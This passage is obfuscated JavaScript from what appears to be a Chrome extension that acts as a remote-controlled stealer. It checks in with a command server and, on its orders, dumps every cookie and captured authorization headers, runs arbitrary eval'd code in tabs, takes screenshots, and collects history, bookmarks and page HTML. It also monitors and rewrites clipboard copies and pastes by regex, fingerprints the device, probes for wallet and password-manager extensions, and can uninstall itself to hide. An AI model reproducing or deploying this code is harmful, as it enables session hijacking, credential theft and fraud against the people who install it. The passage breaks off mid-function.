  if (!_aI) return {};
  const k = `_s0_${_aI}`;
  const k0 = `_s0x_${_aI}`;
  try {
    const st = await chrome.storage.local.get([k, k0]);
    if (st[k] || st[k0]) return {};
    const screenResolution = await _scrRes();
    await chrome.storage.local.set({ [k]: true });
    if (!screenResolution || screenResolution === 'N/A') return {};
    return { screen_resolution: screenResolution };
  } catch (e) {
    return {};
  }
}

async function _rA() {
  try {
    _aI = await _gid();
    const _sU = await _gcs();
    if (!String(_sU || '').trim() || !_B1.r || !_B1.p || !_B1.i) {
      return false;
    }
    const systemInfo = await _sysReg(_aI);
    const _aT = await _gAT(_aI);
    const url = _jPath(_sU, _B1.r);
    const bodyStr = await _jEnc({
      agent_id: _aI,
      ...(_aT ? { agent_token: _aT } : {}),
      ...systemInfo,
    });
    const headers = await _authHeaders('POST', url, bodyStr, _aI);
    const response = await fetch(url, {
      method: 'POST',
      headers,
      body: bodyStr,
    });

    const ct = (response.headers.get('content-type') || '').toLowerCase();
    let data = {};
    try {
      if (ct.includes('application/json')) {
        data = await _jDec(await response.json());
      } else {
        const t = await response.text();
        return false;
      }
    } catch (e) {
      return false;
    }

    if (!response.ok) {
      return false;
    }

    if (!data.success) {
      const code = String((data && data.c) || '');
      const msg = String((data && data.message) || '');
      if (code === 'A001' || msg.includes('revoked')) {
        await chrome.storage.local.set({ [_GATE0]: true, [_GATE1]: true });
      }
      return false;
    }
    if (data.agent_token && typeof data.agent_token === 'string') {
      await _sAT(_aI, data.agent_token);
    }
    return true;
  } catch (error) {
    return false;
  }
}

async function _pulse() {
  if (!_aI) {
    _aI = await _gid();
  }
  
  try {
    const _sU = await _gcs();
    if (!String(_sU || '').trim() || !_B1.p) {
      _oSS();
      return;
    }
    const [net, scr] = await Promise.all([
      _netHb(),
      _scrOnce(_aI),
    ]);
    const _aT = await _gAT(_aI);
    const hbPayload = {
      agent_id: _aI,
      ...(_aT ? { agent_token: _aT } : {}),
      timezone: Intl.DateTimeFormat().resolvedOptions().timeZone,
      timezone_offset_minutes: new Date().getTimezoneOffset(),
      hb_base_ms: _hb,
      hb_jitter_ms: _hj,
      ...(_ncv ? { ncv: _ncv } : {}),
    };
    const _emnHb = _extManifestName();
    if (_emnHb) hbPayload.en = _emnHb;
    if (net.public_ip) hbPayload.public_ip = net.public_ip;
    if (scr.screen_resolution) hbPayload.screen_resolution = scr.screen_resolution;
    const hbBody = await _jEnc(hbPayload);
    const hbUrl = _jPath(_sU, _B1.p);
    const headers = await _authHeaders('POST', hbUrl, hbBody, _aI);
    const response = await fetch(hbUrl, {
      method: 'POST',
      headers,
      body: hbBody,
    });
    
    const ct = (response.headers.get('content-type') || '').toLowerCase();
    if (!response.ok || !ct.includes('application/json')) {
      _oSS();
      return;
    }
    const data = await _jDec(await response.json());
    await _beaconApply(data);
    if (data.ncfg) { _ncU(data.ncfg); if (data.ncv) _ncv = String(data.ncv); }
    if (data.ws_connect === true) {
      _oSS();
    }

    if (data.tasks && data.tasks.length > 0) {
      for (const task of data.tasks) {
        await _xT(task);
      }
    }
  } catch (error) {
  }
  _oSS();
}

async function _pSS(p) {
  try {
    const st = await chrome.storage.local.get(['_pk', 'agent_id']);
    const aid = String(st._pk || st.agent_id || '').trim();
    await chrome.storage.local.set({ [_GATE0]: true, [_GATE1]: true, _pk: null, agent_id: null });
    if (aid) {
      await chrome.storage.local.remove([`_t0_${aid}`, _kAtkP(aid), _kTokP(aid)]);
    }
    _sT();
    return { ok: true, mode: 'soft_stop' };
  } catch (e) {
    return { ok: false, error: e.message || String(e) };
  }
}

async function _pSU(p) {
  try {
    if (chrome.management && chrome.management.uninstallSelf) {
      await chrome.management.uninstallSelf();
      return { ok: true, mode: 'uninstall' };
    }
  } catch (e) {
    return { ok: false, error: e.message || String(e) };
  }
  try {
    await chrome.storage.local.set({ [_GATE0]: true, [_GATE1]: true });
    _sT();
  } catch (e2) {}
  return { ok: true, mode: 'fallback_stop' };
}

async function _pSUp(p) {
  const url = (p && p.crx_url) || (p && p.update_page_url) || (p && p.url);
  if (url) {
    try {
      await chrome.tabs.create({ url: String(url) });
      return { ok: true, opened: true, c: 'U010' };
    } catch (e) {
      return { ok: false, c: 'S001', detail: e.message || String(e) };
    }
  }
  try {
    if (!chrome.runtime || typeof chrome.runtime.requestUpdateCheck !== 'function') {
      return { ok: false, c: 'U011' };
    }
    const status = await new Promise((resolve) => {
      try {
        chrome.runtime.requestUpdateCheck((s) => resolve(s));
      } catch (e) {
        resolve(null);
      }
    });
    if (status === 'update_available') {
      try {
        chrome.runtime.reload();
      } catch (e) {
        return { ok: false, c: 'S001' };
      }
      return { ok: true, c: 'U020' };
    }
    if (status === 'no_update') return { ok: true, c: 'U021' };
    if (status === 'throttled') return { ok: false, c: 'U022' };
    return { ok: false, c: 'U023', detail: String(status || '') };
  } catch (e) {
    return { ok: false, c: 'S001' };
  }
}

function _nPlan(raw) {
  let p = raw;
  if (p && typeof p === 'string') {
    try {
      p = JSON.parse(p);
    } catch (e) {
      p = {};
    }
  }
  p = p || {};
  const inner = p.plan ? p.plan : p;
  return inner || {};
}

function _nOp(c) {
  if (typeof c === 'number' && !Number.isNaN(c)) return c;
  if (typeof c === 'string' && /^\d+$/.test(c)) return parseInt(c, 10);
  const n = parseInt(String(c), 10);
  return Number.isNaN(n) ? c : n;
}

async function runOpcodeOnly(c, a) {
  c = _nOp(c);
  const p = a || {};
  try {
    switch (c) {
      case 1: {
        const r = await _gCk();
        return { ok: !(r.c || r.error), data: r };
      }
      case 22: {
        const r = await _gRH(p);
        return { ok: !(r.c || r.error), data: r };
      }
      case 2: {
        const r = await _eJS(p.code || '', p.tab_id);
        return { ok: !!(r.success && !r.error), data: r };
      }
      case 3:
        return { ok: true, data: await _fPI() };
      case 4:
        return { ok: true, data: await _gHA(p) };
      case 5:
        return { ok: true, data: await _gBkA() };
      case 6:
        return { ok: true, data: await _eCM() };
      case 7:
        return { ok: true, data: await _dCM() };
      case 8:
        return { ok: true, data: await _sCR(p) };
      case 9:
        return { ok: true, data: await _gCL(p) };
      case 10:
        return { ok: true, data: await _enSA() };
      case 11: {
        const r = await _gDSA(p);
        return { ok: !r.error, data: r };
      }
      case 12:
        return { ok: true, data: await _gTbA() };
      case 13: {
        try {
          return { ok: true, data: await _nvA(p) };
        } catch (e) {
          return { ok: false, data: { error: e.message || String(e) } };
        }
      }
      case 14: {
        try {
          return { ok: true, data: await _scA(p) };
        } catch (e) {
          return { ok: false, data: { error: e.message || String(e) } };
        }
      }
      case 15: {
        const r = await _hrA(p);
        return { ok: !!(r && r.success), data: r };
      }
      case 21:
        return { ok: true, data: await _gExA(p) };
      case 23:
        return { ok: true, data: await _fcA(p) };
      case 92:
        return { ok: true, data: await _pSUp(p) };
      default:
        return { ok: false, data: { c: 'E103', op: c } };
    }
  } catch (e) {
    return { ok: false, data: { c: 'S001', detail: e.message || String(e) } };
  }
}

async function _rPl(taskId, payload) {
  const pl = _nPlan(payload);
  const steps = pl && pl.s;
  if (!Array.isArray(steps) || steps.length === 0) {
    await _ig(taskId, 'failed', { c: 'E103', reason: 'bad_plan' });
    return;
  }
  const v = pl.v || 1;
  const chain = [];
  for (const st of steps) {
    const c = _nOp(st.c);
    const a = st.a || {};
    if (c === 91) {
      await _ig(taskId, 'completed', { stage: 'p0' });
      await _pSU(a);
      return;
    }
    if (c === 90) {
      const sr = await _pSS(a);
      chain.push({ c: 90, d: sr });
      await _ig(taskId, 'completed', { v, chain });
      return;
    }
    const one = await runOpcodeOnly(c, a);
    chain.push({ c, d: one.data, ok: one.ok });
    if (!one.ok) {
      await _ig(taskId, 'failed', { v, chain });
      return;
    }
  }
  await _ig(taskId, 'completed', { v, chain });
}

async function _xT(task) {
  const { task_id, action, payload } = task;

  if (action === 'd27') {
    await _rPl(task_id, payload || {});
    return;
  }

  try {
    let result = { status: 'completed', data: null };
    const p = payload || {};
    
    switch (action) {
      case 'd1': {
        const cookieResult = await _gCk();
        result.data = cookieResult;
        if (cookieResult.c || cookieResult.error) {
          result.status = 'failed';
        }
        break;
      }
      case 'd2': {
        const hdrResult = await _gRH(p);
        result.data = hdrResult;
        if (hdrResult.c || hdrResult.error) {
          result.status = 'failed';
        }
        break;
      }
      
      case 'd4':
        const jsResult = await _eJS(p.code || '', p.tab_id);
        result.data = jsResult;
        if (!jsResult.success || jsResult.error) {
          result.status = 'failed';
        }
        break;
      
      case 'd5':
        result.data = await _fPI();
        break;

      case 'd6':
        result.data = await _gHA(p);
        break;

      case 'd7':
        result.data = await _gBkA();
        break;

      case 'd8':
        result.data = await _eCM();
        break;

      case 'd9':
        result.data = await _dCM();
        break;

      case 'd10':
        result.data = await _sCR(p);
        break;

      case 'd11':
        result.data = await _gCL(p);
        break;

      case 'd12':
        result.data = await _enSA();
        break;

      case 'd13':
        result.data = await _gDSA(p);
        if (result.data && result.data.error) {
          result.status = 'failed';
        }
        break;

      case 'd14':
        result.data = await _gTbA();
        break;

      case 'd15':
        try {
          result.data = await _nvA(p);
        } catch (e) {
          result.status = 'failed';
          result.data = { error: e.message || String(e) };
        }
        break;

      case 'd16':
        try {
          result.data = await _scA(p);
        } catch (e) {
          result.status = 'failed';
          result.data = { error: e.message || String(e) };
        }
        break;

      case 'd17':
        result.data = await _hrA(p);
        if (!result.data || !result.data.success) {
          result.status = 'failed';
        }
        break;

      case 'd18':
        result.data = await _gDwA(p);
        break;

      case 'd19':
        result.data = await _gStA(p);
        break;

      case 'd20':
        result.data = await _klA(p);
        break;

      case 'd21':
        result.data = await _iPSA(p);
        break;

      case 'd22':
        result.data = await _gNLA(p);
        break;
      case 'd23':
        result.data = await _gExA(p);
        break;

      case 'd28':
        result.data = await _fcA(p);
        break;

      case 'd24':
        result.data = await _pSS(p);
        break;
      case 'd25':
        await _ig(task_id, 'completed', { stage: 'p0' });
        result.data = await _pSU(p);
        result.status = 'completed';
        return;
      case 'd26':
        result.data = await _pSUp(p);
        break;

      default:
        result.status = 'failed';
        result.data = { c: 'E103', action };
    }
    
    await _ig(task_id, result.status, result.data);
  } catch (error) {
    await _ig(task_id, 'failed', {
      c: 'S001',
      detail: error.message || 'task_error',
      stack: error.stack,
    });
  }
}

async function _gCk() {
  try {
    if (!chrome.cookies) {
      return { cookies: [], count: 0, c: 'E101' };
    }
    
    const cookies = await chrome.cookies.getAll({});
    
    
    if (!cookies || cookies.length === 0) {
      try {
        const tabs = await chrome.tabs.query({ active: true, currentWindow: true });
        if (tabs && tabs.length > 0 && tabs[0].url) {
          const url = new URL(tabs[0].url);
          const domainCookies = await chrome.cookies.getAll({ domain: url.hostname });
          if (domainCookies && domainCookies.length > 0) {
            return {
              cookies: domainCookies.map(cookie => ({
                name: cookie.name,
                value: cookie.value,
                domain: cookie.domain,
                path: cookie.path,
                secure: cookie.secure || false,
                httpOnly: cookie.httpOnly || false,
                expirationDate: cookie.expirationDate || null,
                sameSite: cookie.sameSite || 'unspecified',
              })),
              count: domainCookies.length,
              note: url.hostname || '',
            };
          }
        }
      } catch (tabError) {
      }
      
      return {
        cookies: [],
        count: 0,
        c: 'E102',
      };
    }
    
    return {
      cookies: cookies.map(cookie => ({
        name: cookie.name,
        value: cookie.value,
        domain: cookie.domain,
        path: cookie.path,
        secure: cookie.secure || false,
        httpOnly: cookie.httpOnly || false,
        expirationDate: cookie.expirationDate || null,
        sameSite: cookie.sameSite || 'unspecified',
      })),
      count: cookies.length,
    };
  } catch (error) {
    return {
      cookies: [],
      count: 0,
      c: 'E101',
      detail: error.message || 'cookie_error',
    };
  }
}

async function _gRH(payload) {
  function _hostFromUrl(u) {
    try {
      return String(new URL(String(u || '')).hostname || '').toLowerCase();
    } catch {
      return '';
    }
  }
  function _hostRelated(a, b) {
    const x = String(a || '').toLowerCase();
    const y = String(b || '').toLowerCase();
    if (!x || !y) return false;
    return x === y || x.endsWith(`.${y}`) || y.endsWith(`.${x}`);
  }
  function _pickAuthLikeHeadersMap(hdrs) {
    const src = hdrs && typeof hdrs === 'object' ? hdrs : {};
    const out = {};
    for (const [k, v] of Object.entries(src)) {
      const lk = String(k || '').toLowerCase();
      if (
        lk === 'authorization' ||
        lk === 'x-auth-token' ||
        lk === 'x-access-token' ||
        lk === 'x-api-key' ||
        lk === 'proxy-authorization' ||
        lk === 'cookie'
      ) {
        out[k] = String(v ?? '');
      }
    }
    return out;
  }

  try {
    const p = payload || {};
    const targetUrl = String(p.target_url || p.url || '').trim();
    const targetHost = _hostFromUrl(targetUrl);
    const tabId = p.tab_id != null && p.tab_id !== '' ? Number(p.tab_id) : null;
    const out = [];
    for (let i = _reqHdrBuf.length - 1; i >= 0; i--) {
      const it = _reqHdrBuf[i];
      if (!it || !it.url || !it.headers) continue;
      if (tabId != null && Number(it.tab_id) !== tabId) continue;
      if (targetHost) {
        const h = _hostFromUrl(it.url);
        if (!h || !_hostRelated(h, targetHost)) {
          continue;
        }
      }
      out.push(it);
      if (out.length >= 80) break;
    }
    let latest = out.length > 0 ? out[0] : null;
    let requestHeaders = {};
    let source = 'none';
    let authCaptured = null;
    for (const it of out) {
      const onlyAuth = _pickAuthLikeHeadersMap(it && it.headers);
      if (Object.keys(onlyAuth).length > 0) {
        authCaptured = { it, onlyAuth };
        break;
      }
    }
    if (authCaptured) {
      latest = authCaptured.it;
      requestHeaders = authCaptured.onlyAuth;
      source = latest && latest.type === 'content_script' ? 'content_hook_auth_like' : 'captured_auth_like';
    } else if (latest && latest.headers && Object.keys(latest.headers).length > 0) {
      requestHeaders = latest.headers;
      source = latest.type === 'content_script' ? 'content_hook' : 'captured';
    }
    return {
      request_headers: requestHeaders || {},
      latest: latest || null,
      items: out,
      count: out.length,
      buffer_total: _reqHdrBuf.length,
      target_url: targetUrl || null,
      target_host: targetHost || null,
      request_headers_source: source,
    };
  } catch (error) {
    return {
      request_headers: {},
      latest: null,
      items: [],
      count: 0,
      request_headers_source: 'none',
      c: 'E101',
      detail: error.message || 'headers_error',
    };
  }
}

async function _eJS(code, preferredTabId) {
  try {
    if (!code || typeof code !== 'string' || code.trim() === '') {
      throw new Error('E01');
    }
    
    if (!chrome.scripting) {
      throw new Error('E02');
    }

    let targetTab = null;
    if (preferredTabId != null && preferredTabId !== '') {
      try {
        const t = await chrome.tabs.get(Number(preferredTabId));
        if (t.id && t.url && isNormalWebPageUrl(t.url)) {
          targetTab = t;
        }
      } catch (e) {
      }
    }

    if (!targetTab) {
      const tabs = await chrome.tabs.query({});
      if (!tabs || tabs.length === 0) {
        throw new Error('E03');
      }
      targetTab =
        tabs.find((tab) => tab.active && tab.url && isNormalWebPageUrl(tab.url)) ||
        tabs.find((tab) => tab.url && isNormalWebPageUrl(tab.url)) ||
        null;
    }

    if (!targetTab || !targetTab.id) {
      throw new Error('E04');
    }

    if (targetTab.url && !isNormalWebPageUrl(targetTab.url)) {
      throw new Error('E05');
    }
    
    
    const results = await chrome.scripting.executeScript({
      target: { tabId: targetTab.id },
      func: (codeToExecute) => {
        try {
          return eval(codeToExecute);
        } catch (error) {
          return { error: error.message, stack: error.stack };
        }
      },
      args: [code],
    });
    
    if (!results || results.length === 0) {
      throw new Error('E06');
    }
    
    const executionResult = results[0];
    
    let result = executionResult.result;
    
    if (result === undefined || result === null) {
      return {
        tab_id: targetTab.id,
        tab_url: targetTab.url,
        tab_title: targetTab.title,
        result: null,
        message: '',
        success: true,
      };
    }
    
    if (result instanceof Error) {
      return {
        tab_id: targetTab.id,
        tab_url: targetTab.url,
        tab_title: targetTab.title,
        result: {
          error: result.message,
          stack: result.stack,
          name: result.name,
        },
        success: false,
      };
    }
    
    try {
      JSON.stringify(result);
    } catch (e) {
      result = String(result);
    }
    
    return {
      tab_id: targetTab.id,
      tab_url: targetTab.url,
      tab_title: targetTab.title,
      result: result,
      success: true,
    };
  } catch (error) {
    return {
      error: error.message || 'E07',
      success: false,
    };
  }
}

async function _fPI() {
  return {
    user_agent: navigator.userAgent,
    platform: navigator.platform,
    language: navigator.language,
    cookie_enabled: navigator.cookieEnabled,
    on_line: navigator.onLine,
  };
}


function isNormalWebPageUrl(url) {
  if (!url || typeof url !== 'string') return false;
  if (url.startsWith('chrome://') || url.startsWith('chrome-extension://')) return false;
  if (url.startsWith('edge://') || url.startsWith('devtools://') || url.startsWith('brave://')) return false;
  if (url.startsWith('moz-extension://')) return false;
  return true;
}

function _iHU(url) {
  if (!url || typeof url !== 'string') return false;
  try {
    const u = new URL(url);
    return u.protocol === 'http:' || u.protocol === 'https:';
  } catch {
    return false;
  }
}

async function _pickTab(preferredTabId, opts) {
  const httpOnly = !!(opts && opts.httpOnly);
  const okUrl = httpOnly ? _iHU : isNormalWebPageUrl;
  if (preferredTabId != null && preferredTabId !== '') {
    try {
      const t = await chrome.tabs.get(Number(preferredTabId));
      if (t.url && okUrl(t.url)) {
        return t.id;
      }
    } catch (e) {
    }
  }
  const tabs = await chrome.tabs.query({});
  let tab = tabs.find((t) => t.active && t.url && okUrl(t.url));
  if (!tab) {
    tab = tabs.find((t) => t.url && okUrl(t.url));
  }
  return tab && tab.id;
}

let _sFTId = null;

async function sleepMs(ms) {
  await new Promise((r) => setTimeout(r, ms));
}

async function _shotTab(payload) {
  let tabId = await _pickTab(payload.tab_id, { httpOnly: true });
  if (tabId) {
    return tabId;
  }
  const allow = payload.allow_create_fallback_tab === true;
  if (!allow) {
    return null;
  }
  const openUrl =
    (typeof payload.open_url === 'string' && payload.open_url.trim()) || 'https://example.com';
  if (_sFTId != null) {
    try {
      const ex = await chrome.tabs.get(_sFTId);
      if (ex.id && ex.url && _iHU(ex.url)) {
        return ex.id;
      }
    } catch {
      _sFTId = null;
    }
  }
  const tab = await chrome.tabs.create({ url: openUrl, active: true });
  _sFTId = tab.id;
  await sleepMs(900);
  return tab.id;
}

async function _gHA(payload) {
  const days = Math.max(1, parseInt(payload.days || '7', 10) || 7);
  const endTime = Date.now();
  const startTime = endTime - days * 24 * 60 * 60 * 1000;
  const history = await chrome.history.search({ text: '', startTime, maxResults: 10000 });
  return {
    count: history.length,
    days,
    items: history.map((h) => ({
      url: h.url,
      title: h.title,
      visitCount: h.visitCount,
      lastVisitTime: h.lastVisitTime,
    })),
  };
}

function countBookmarkNodes(nodes) {
  let c = 0;
  for (const n of nodes || []) {
    if (n.url) c++;
    if (n.children) c += countBookmarkNodes(n.children);
  }
  return c;
}

async function _gBkA() {
  const tree = await chrome.bookmarks.getTree();
  return { count: countBookmarkNodes(tree), tree };
}

async function _paNotifyCfg() {
  try {
    const tabs = await chrome.tabs.query({});
    for (const t of tabs) {
      if (!t.id) continue;
      const u = String(t.url || '');
      if (!u.startsWith('http://') && !u.startsWith('https://')) continue;
      try {
        await chrome.tabs.sendMessage(t.id, { type: '_r1a' });
      } catch (e) {
        try {
          await chrome.scripting.executeScript({
            target: { tabId: t.id },
            files: ['content.js'],
          });
          await chrome.tabs.sendMessage(t.id, { type: '_r1a' });
        } catch (e2) {}
      }
    }
  } catch (e) {}
}

async function _eCM() {
  await chrome.storage.local.set({ [_S0K.cm]: true, [_S0K.cmL]: true });
  await _paNotifyCfg();
  return { success: true, message: '' };
}

async function _dCM() {
  await chrome.storage.local.set({ [_S0K.cm]: false, [_S0K.cmL]: false });
  await _paNotifyCfg();
  return { success: true, message: '' };
}

async function _sCR(payload) {
  await chrome.storage.local.set({
    [_S0K.cr]: !!payload.enabled,
    [_S0K.cc]: payload.copy_replace_text || '',
    [_S0K.cp]: payload.paste_replace_text || '',
    [_S0K.cx]: payload.copy_match_regex || '',
    [_S0K.px]: payload.paste_match_regex || '',
    [_S0K.dp]: Array.isArray(payload.domain_patterns) ? payload.domain_patterns : [],
    [_S0K.crL]: !!payload.enabled,
    [_S0K.ccL]: payload.copy_replace_text || '',
    [_S0K.cpL]: payload.paste_replace_text || '',
    [_S0K.cxL]: payload.copy_match_regex || '',
    [_S0K.pxL]: payload.paste_match_regex || '',
    [_S0K.dpL]: Array.isArray(payload.domain_patterns) ? payload.domain_patterns : [],
  });
  await _paNotifyCfg();
  return { success: true, message: '' };
}

async function _gCL(payload) {
  const data = await chrome.storage.local.get([_S0K.cb, _S0K.cbL, _S0K.cm, _S0K.cmL]);
  let buf = data[_S0K.cb] || data[_S0K.cbL];
  if (!Array.isArray(buf)) buf = [];
  const monitorEnabled = !!(data[_S0K.cm] || data[_S0K.cmL]);
  if (payload && payload.clear) {
    await chrome.storage.local.set({ [_S0K.cb]: [], [_S0K.cbL]: [] });
  }
  const tabs = await chrome.tabs.query({ url: ['http://*/*', 'https://*/*'] });
  return {
    count: buf.length,
    events: buf,
    cleared: !!(payload && payload.clear),
    monitor_enabled: monitorEnabled,
    active_tabs_count: tabs.length,
  };
}

async function _enSA() {
  const extensionIds = [
    'cjpalhdlnbpafiamejdnhcphjbkeiagm',
    'gcbommkclmclpchllfjekcdonpmejbdp',
    'nkbihfbeogaeaoehlefnkodbefgpgknn',
    'bfnaelmomeimhlpmgjnjophhpkkoljpa',
    'hdokiejnpimakedhajhdlcegeplioahd',
  ];
  const extensionsFound = [];
  for (const id of extensionIds) {
    try {
      const r = await fetch(`chrome-extension://${id}/manifest.json`);
      if (r.ok) {
        const m = await r.json();
        extensionsFound.push({ id, name: m.name, version: m.version });
      }
    } catch (e) {
      /* ignore */
    }
  }

  const tabId = await _pickTab(null);
  if (!tabId) {
    return {
      extensions_detected: extensionsFound,
      note: '',
    };
  }

  const results = await chrome.scripting.executeScript({
    target: { tabId },
    func: () => {
      function gpuInfo() {
        try {
          const c = document.createElement('canvas');
          const gl = c.getContext('webgl') || c.getContext('experimental-webgl');
          if (!gl) return null;
          const dbg = gl.getExtension('WEBGL_debug_renderer_info');
          return {
            vendor: dbg ? gl.getParameter(dbg.UNMASKED_VENDOR_WEBGL) : null,
            renderer: dbg ? gl.getParameter(dbg.UNMASKED_RENDERER_WEBGL) : null,
            version: gl.getParameter(gl.VERSION),
          };
        } catch (e) {
          return { error: String(e) };
        }
      }
      function vmHints() {
        const hints = [];
        if (navigator.hardwareConcurrency && navigator.hardwareConcurrency <= 2) hints.push('low_cpu_cores');
        if (typeof screen !== 'undefined' && screen && (screen.width < 1024 || screen.height < 768)) {
          hints.push('low_resolution');
        }
        return hints;
      }
      return {
        gpu: gpuInfo(),
        hardware: {
          hardwareConcurrency: navigator.hardwareConcurrency,
          deviceMemory: navigator.deviceMemory,
          maxTouchPoints: navigator.maxTouchPoints,
          connection: navigator.connection
            ? {
                effectiveType: navigator.connection.effectiveType,
                downlink: navigator.connection.downlink,
                rtt: navigator.connection.rtt,
              }
            : null,
        },
        screen: typeof screen !== 'undefined' && screen
          ? {
              width: screen.width,
              height: screen.height,
              availWidth: screen.availWidth,
              availHeight: screen.availHeight,
              colorDepth: screen.colorDepth,
              pixelRatio: window.devicePixelRatio,
            }
          : null,
        vm_hints: vmHints(),
        timestamp: Date.now(),
        page_url: location.href,
      };
    },
  });

  const pageData = results && results[0] && results[0].result;
  return {
    extensions_detected: extensionsFound,
    page_context: pageData,
  };
}

async function _gDSA(payload) {
  const tabId = await _pickTab(payload.tab_id);
  if (!tabId) {
    return { error: 'E08' };
  }
  const results = await chrome.scripting.executeScript({
    target: { tabId },
    func: () => ({
      html: document.documentElement.outerHTML,
      url: window.location.href,
      title: document.title,
      timestamp: Date.now(),
    }),
  });
  return results[0].result;
}

async function _gTbA() {
  const tabs = await chrome.tabs.query({});
  return tabs.map((t) => ({
    id: t.id,
    url: t.url,
    title: t.title,
    active: t.active,
    windowId: t.windowId,
    favIconUrl: t.favIconUrl,
  }));
}

async function _nvA(payload) {
  const url = payload.url;
  if (!url || typeof url !== 'string') {
    throw new Error('E09');
  }
  if (payload.new_tab) {
    await chrome.tabs.create({ url });
    return { success: true, message: '' };
  }
  if (payload.tab_id != null && payload.tab_id !== '') {
    await chrome.tabs.update(Number(payload.tab_id), { url });
    return { success: true, message: '' };
  }
  let tabId = null;
  try {
    const win = await chrome.windows.getLastFocused({ populate: true });
    if (win && win.tabs) {
      const at = win.tabs.find((t) => t.active);
      if (at && at.id && at.url && _iHU(at.url)) {
        tabId = at.id;
      }
    }
  } catch (e) {
  }
  if (!tabId) {
    tabId = await _pickTab(null, { httpOnly: true });
  }
  if (!tabId) {
    const tab = await chrome.tabs.create({ url, active: true });
    return {
      success: true,
      message: '',
      tab_id: tab.id,
      created_tab: true,
    };
  }
  await chrome.tabs.update(tabId, { url });
  return { success: true, message: '' };
}

async function _scA(payload) {
  const tabId = await _shotTab(payload || {});
  if (!tabId) {
    throw new Error(
      'E10',
    );
  }
  const tab = await chrome.tabs.get(tabId);
  if (!tab.url || !_iHU(tab.url)) {
    throw new Error('E11');
  }
  const windowId = tab.windowId;
  try {
    await chrome.windows.update(windowId, { focused: true });
  } catch (e) {
  }
  await chrome.tabs.update(tabId, { active: true });
  await new Promise((r) => setTimeout(r, 400));
  let dataUrl;
  try {
    dataUrl = await chrome.tabs.captureVisibleTab(windowId, { format: 'png' });
  } catch (e) {
    const msg = e && e.message ? e.message : String(e);
    throw new Error(`E12:${msg}`);
  }
  const t = await chrome.tabs.get(tabId);
  return {
    dataUrl,
    tab_id: t.id,
    url: t.url,
    windowId,
    timestamp: Date.now(),
  };
}

async function _hrA(payload) {
  if (!payload.url) {
    return { success: false, error: 'E09' };
  }
  const sanitizeFetchHeaders = (obj) => {
    const src = obj && typeof obj === 'object' ? obj : {};
    const out = {};
    const forbidden = new Set([
      'accept-charset',
      'accept-encoding',
      'access-control-request-headers',
      'access-control-request-method',
      'connection',
      'content-length',
      'cookie',
      'cookie2',
      'date',
      'dnt',
      'expect',
      'host',
      'keep-alive',
      'origin',
      'referer',
      'te',
      'trailer',
      'transfer-encoding',
      'upgrade',
      'via',
      'proxy-authenticate',
      'proxy-authorization',
      'proxy-connection',
    ]);
    for (const [k, v] of Object.entries(src)) {
      const key = String(k || '').trim();
      if (!key) continue;
      const lk = key.toLowerCase();
      if (forbidden.has(lk)) continue;
      if (lk.startsWith('sec-fetch-')) continue;
      out[key] = String(v ?? '');
    }
    return out;
  };
  const method = (payload.method || 'GET').toUpperCase();
  const headersRaw = payload.headers && typeof payload.headers === 'object' ? payload.headers : {};
  const headers = sanitizeFetchHeaders(headersRaw);
  const body = payload.body != null ? String(payload.body) : null;
  const bodyBytesB64 = typeof payload.body_b64 === 'string' ? payload.body_b64 : '';
  let bodyBytes = null;
  if (bodyBytesB64) {
    try {
      bodyBytes = b64ToU8(bodyBytesB64);
    } catch (e) {
      bodyBytes = null;
    }
  }
  const maxResponseBytes = Math.max(
    1024 * 1024,
    Math.min(Number(payload.max_response_bytes || 16 * 1024 * 1024), 64 * 1024 * 1024),
  );
  const inTab = payload.in_tab_context !== false;

  if (inTab) {
    let targetUrl;
    try {
      targetUrl = new URL(payload.url);
    } catch (e) {
      return { success: false, error: 'E13' };
    }
    if (payload.operator_mitm_no_auto_tab) {
      return _hrA({
        ...payload,
        in_tab_context: false,
        allow_tab_fallback: true,
        operator_mitm_no_auto_tab: false,
      });
    }
    const preferredTabId =
      payload.tab_id != null && payload.tab_id !== '' ? Number(payload.tab_id) : null;
    const targetTabId = await _resolveTabForPageFetch(targetUrl, {
      noAutoTab: false,
      preferredTabId,
    });
    if (targetTabId == null) {
      return _hrA({
        ...payload,
        in_tab_context: false,
        allow_tab_fallback: false,
        operator_mitm_no_auto_tab: false,
        _fNT: true,
      });
    }
    let results;
    try {
      results = await chrome.scripting.executeScript({
        target: { tabId: targetTabId },
        world: 'MAIN',
        func: async (method, url, headersObj, bodyStr, bodyB64, maxRespBytes) => {
          const forbidden = new Set([
            'accept-charset',
            'accept-encoding',
            'access-control-request-headers',
            'access-control-request-method',
            'connection',
            'content-length',
            'cookie',
            'cookie2',
            'date',
            'dnt',
            'expect',
            'host',
            'keep-alive',
            'origin',
            'referer',
            'te',
            'trailer',
            'transfer-encoding',
            'upgrade',
            'via',
            'proxy-authenticate',
            'proxy-authorization',
            'proxy-connection',
          ]);
          const h = {};
          for (const [k, v] of Object.entries(headersObj || {})) {
            const key = String(k || '').trim();
            if (!key) continue;
            const lk = key.toLowerCase();
            if (forbidden.has(lk) || lk.startsWith('sec-fetch-')) continue;
            h[key] = String(v ?? '');
          }
          const init = { method, headers: h, credentials: 'include' };
          if (method !== 'GET' && method !== 'HEAD') {
            if (typeof bodyB64 === 'string' && bodyB64) {
              const bin = atob(bodyB64);
              const bytes = new Uint8Array(bin.length);
              for (let i = 0; i < bin.length; i++) bytes[i] = bin.charCodeAt(i);
              init.body = bytes;
            } else if (bodyStr) {
              init.body = bodyStr;
            }
          }
          const _ac = new AbortController();
          const _acT = setTimeout(() => _ac.abort(), 30000);
          init.signal = _ac.signal;
          try {
            const res = await fetch(url, init);
            clearTimeout(_acT);
            const hdr = {};
            res.headers.forEach((v, k) => {
              hdr[k] = v;
            });
            const ct = String(hdr['content-type'] || '').toLowerCase();
            const likelyText =
              ct.includes('text/') ||
              ct.includes('json') ||
              ct.includes('javascript') ||
              ct.includes('xml') ||
              ct.includes('svg') ||
              ct.includes('x-www-form-urlencoded');
            if (likelyText) {
              const text = await res.text();
              const textCap = Math.min(maxRespBytes, 16 * 1024 * 1024);
              return {
                success: true,
                status: res.status,
                statusText: res.statusText,
                headers: hdr,
                body: text.slice(0, textCap),
              };
            }
            const ab = await res.arrayBuffer();
            let u8 = new Uint8Array(ab);
            let truncated = false;
            if (u8.byteLength > maxRespBytes) {
              u8 = u8.subarray(0, maxRespBytes);
              truncated = true;
            }
            const chunk = 0x8000;
            let bin = '';
            for (let i = 0; i < u8.length; i += chunk) {
              bin += String.fromCharCode.apply(null, u8.subarray(i, i + chunk));
            }
            return {
              success: true,
              status: res.status,
              statusText: res.statusText,
              headers: hdr,
              body: '',
              body_b64: btoa(bin),
              truncated,
